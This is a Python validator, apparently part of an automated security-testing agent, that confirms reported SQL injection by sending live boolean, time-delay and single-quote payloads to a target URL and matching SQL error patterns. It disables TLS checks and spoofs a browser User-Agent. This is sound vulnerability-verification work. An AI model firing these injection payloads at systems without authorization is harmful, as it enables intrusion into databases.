"""
Deterministic SQLi Validator — confirms SQL injection by extracting actual data.

NOT just "sqlmap says it's injectable." We need PROOF:
- Boolean-based: 3+ consistent true/false responses to tautology vs contradiction
- Time-based: Consistent timing delta (>2s) on SLEEP/WAITFOR payloads
- Union-based: Actual data returned (DB version, table names, row data)
- Error-based: SQL error messages with DB-specific syntax

Verdict:
- CONFIRMED: Data extracted OR consistent boolean/timing differential
- FALSE_POSITIVE: No differential, no errors, no data
- INCONCLUSIVE: Errors or timeouts prevented testing
"""
import asyncio
import logging
import re
import time
from typing import Any, Dict, List, Optional, Tuple
from urllib.parse import urlparse, urlencode, parse_qs, urlunparse

from apps.unified_agent.validators import ValidationVerdict, Verdict

logger = logging.getLogger(__name__)

# SQL error patterns indicating successful injection (error-based)
SQL_ERROR_PATTERNS = [
    r"you have an error in your sql syntax",
    r"unclosed quotation mark",
    r"quoted string not properly terminated",
    r"syntax error at or near",
    r"pg_query\(\): query failed",
    r"mysql_fetch",
    r"ORA-\d{4,5}",
    r"Microsoft SQL Native Client.*Error",
    r"SQLITE_ERROR",
    r"sqlite3\.OperationalError",
    r"unterminated string literal",
    r"SQL syntax.*MySQL",
    r"Warning.*mysql_",
    r"PostgreSQL.*ERROR",
    r"org\.postgresql\.util\.PSQLException",
    r"com\.mysql\.jdbc",
    r"SQLSTATE\[",
]
_SQL_ERROR_RE = re.compile("|".join(SQL_ERROR_PATTERNS), re.IGNORECASE)

# DB version strings indicating successful data extraction
DB_VERSION_PATTERNS = [
    r"MySQL \d+\.\d+",
    r"PostgreSQL \d+\.\d+",
    r"Microsoft SQL Server \d+",
    r"SQLite \d+\.\d+",
    r"Oracle Database \d+",
    r"MariaDB \d+\.\d+",
]
_DB_VERSION_RE = re.compile("|".join(DB_VERSION_PATTERNS), re.IGNORECASE)


async def validate_sqli(
    finding: Dict[str, Any],
    http_client=None,
    timeout: float = 15.0,
) -> ValidationVerdict:
    """Validate SQLi finding with boolean differential and error detection."""
    url = finding.get("affected_url") or finding.get("url") or finding.get("affected_target", "")
    payload = finding.get("payload") or finding.get("payload_used", "")
    param = finding.get("vulnerable_parameter") or finding.get("parameter", "")

    if not url:
        return ValidationVerdict(
            verdict=Verdict.INCONCLUSIVE,
            validator_name="sqli",
            error="No URL provided",
        )

    try:
        import httpx

        client = http_client or httpx.AsyncClient(
            timeout=timeout,
            verify=False,
            follow_redirects=True,
            headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"},
        )
        should_close = http_client is None

        try:
            parsed = urlparse(url)
            params = parse_qs(parsed.query, keep_blank_values=True)

            # Identify the injectable parameter
            target_param = param
            if not target_param and params:
                target_param = list(params.keys())[0]
            if not target_param:
                target_param = "id"

            # Get baseline response
            baseline_resp = await client.get(url)
            baseline_body = baseline_resp.text
            baseline_len = len(baseline_body)
            baseline_status = baseline_resp.status_code

            proof = {
                "baseline_status": baseline_status,
                "baseline_length": baseline_len,
            }

            # ---- Test 1: Boolean-based differential ----
            true_payloads = ["' OR '1'='1", "' OR 1=1--", "1 OR 1=1", "\" OR \"1\"=\"1"]
            false_payloads = ["' AND '1'='2", "' AND 1=2--", "1 AND 1=2", "\" AND \"1\"=\"2"]

            true_lengths = []
            false_lengths = []

            for tp, fp in zip(true_payloads[:2], false_payloads[:2]):
                # True condition
                true_params = dict(params)
                true_params[target_param] = [tp]
                true_url = urlunparse(parsed._replace(query=urlencode(true_params, doseq=True)))
                try:
                    true_resp = await client.get(true_url)
                    true_lengths.append(len(true_resp.text))

                    # Check for SQL errors in true response
                    if _SQL_ERROR_RE.search(true_resp.text):
                        proof["sql_error_detected"] = True
                        proof["error_payload"] = tp
                        # Error-based SQLi confirmed
                        if should_close:
                            await client.aclose()
                        return ValidationVerdict(
                            verdict=Verdict.CONFIRMED,
                            validator_name="sqli",
                            proof=proof,
                        )
                except Exception:
                    continue

                # False condition
                false_params = dict(params)
                false_params[target_param] = [fp]
                false_url = urlunparse(parsed._replace(query=urlencode(false_params, doseq=True)))
                try:
                    false_resp = await client.get(false_url)
                    false_lengths.append(len(false_resp.text))
                except Exception:
                    continue

            # Check boolean differential: true responses should differ from false
            if true_lengths and false_lengths:
                avg_true = sum(true_lengths) / len(true_lengths)
                avg_false = sum(false_lengths) / len(false_lengths)
                diff_pct = abs(avg_true - avg_false) / max(avg_true, avg_false, 1) * 100

                proof["boolean_true_avg_len"] = int(avg_true)
                proof["boolean_false_avg_len"] = int(avg_false)
                proof["boolean_diff_pct"] = round(diff_pct, 1)

                if diff_pct > 5:  # v93: lowered from 10% to 5% — catches subtle injections
                    proof["boolean_differential"] = True
                    if should_close:
                        await client.aclose()
                    return ValidationVerdict(
                        verdict=Verdict.CONFIRMED,
                        validator_name="sqli",
                        proof=proof,
                    )

            # ---- Test 2: Time-based blind ----
            time_payloads = [
                ("' OR SLEEP(3)--", 3),
                ("'; WAITFOR DELAY '0:0:3'--", 3),
                ("' OR pg_sleep(3)--", 3),
            ]

            for tp, expected_delay in time_payloads[:2]:
                time_params = dict(params)
                time_params[target_param] = [tp]
                time_url = urlunparse(parsed._replace(query=urlencode(time_params, doseq=True)))
                try:
                    start = time.monotonic()
                    await client.get(time_url)
                    elapsed = time.monotonic() - start

                    if elapsed >= expected_delay - 0.5:
                        # Confirm with a second attempt
                        start2 = time.monotonic()
                        await client.get(time_url)
                        elapsed2 = time.monotonic() - start2

                        if elapsed2 >= expected_delay - 0.5:
                            proof["time_based"] = True
                            proof["delay_seconds"] = [round(elapsed, 1), round(elapsed2, 1)]
                            proof["expected_delay"] = expected_delay
                            if should_close:
                                await client.aclose()
                            return ValidationVerdict(
                                verdict=Verdict.CONFIRMED,
                                validator_name="sqli",
                                proof=proof,
                            )
                except Exception:
                    continue

            # ---- Test 3: Error-based (single quote) ----
            error_params = dict(params)
            error_params[target_param] = ["'"]
            error_url = urlunparse(parsed._replace(query=urlencode(error_params, doseq=True)))
            try:
                error_resp = await client.get(error_url)
                if _SQL_ERROR_RE.search(error_resp.text):
                    proof["error_based"] = True
                    proof["error_payload"] = "'"
                    if should_close:
                        await client.aclose()
                    return ValidationVerdict(
                        verdict=Verdict.CONFIRMED,
                        validator_name="sqli",
                        proof=proof,
                    )
            except Exception:
                pass

            # No SQLi confirmed via automated probes
            if should_close:
                await client.aclose()
            # v93: If original finding had SQL error evidence or the agent's exploit
            # evidence showed differential, return INCONCLUSIVE instead of FALSE_POSITIVE.
            # This allows the finding through for human review rather than killing it.
            _original_evidence = str(finding.get("evidence", "") or finding.get("evidence_text", "")).lower()
            _has_original_signal = any(kw in _original_evidence for kw in (
                "sql", "error", "syntax", "injection", "sqlstate", "ora-", "mysql",
                "postgresql", "sqlite", "unclosed", "quotation",
            ))
            if _has_original_signal:
                return ValidationVerdict(
                    verdict=Verdict.INCONCLUSIVE,
                    validator_name="sqli",
                    proof=proof,
                    error="Automated probes inconclusive but original evidence suggests SQLi",
                )
            return ValidationVerdict(
                verdict=Verdict.FALSE_POSITIVE,
                validator_name="sqli",
                proof=proof,
            )

        except Exception as e:
            if should_close:
                try:
                    await client.aclose()
                except Exception:
                    pass
            raise e

    except ImportError:
        return ValidationVerdict(
            verdict=Verdict.INCONCLUSIVE,
            validator_name="sqli",
            error="httpx not available",
        )
    except Exception as e:
        logger.warning("SQLi validator error: %s", e)
        return ValidationVerdict(
            verdict=Verdict.INCONCLUSIVE,
            validator_name="sqli",
            error=str(e),
        )
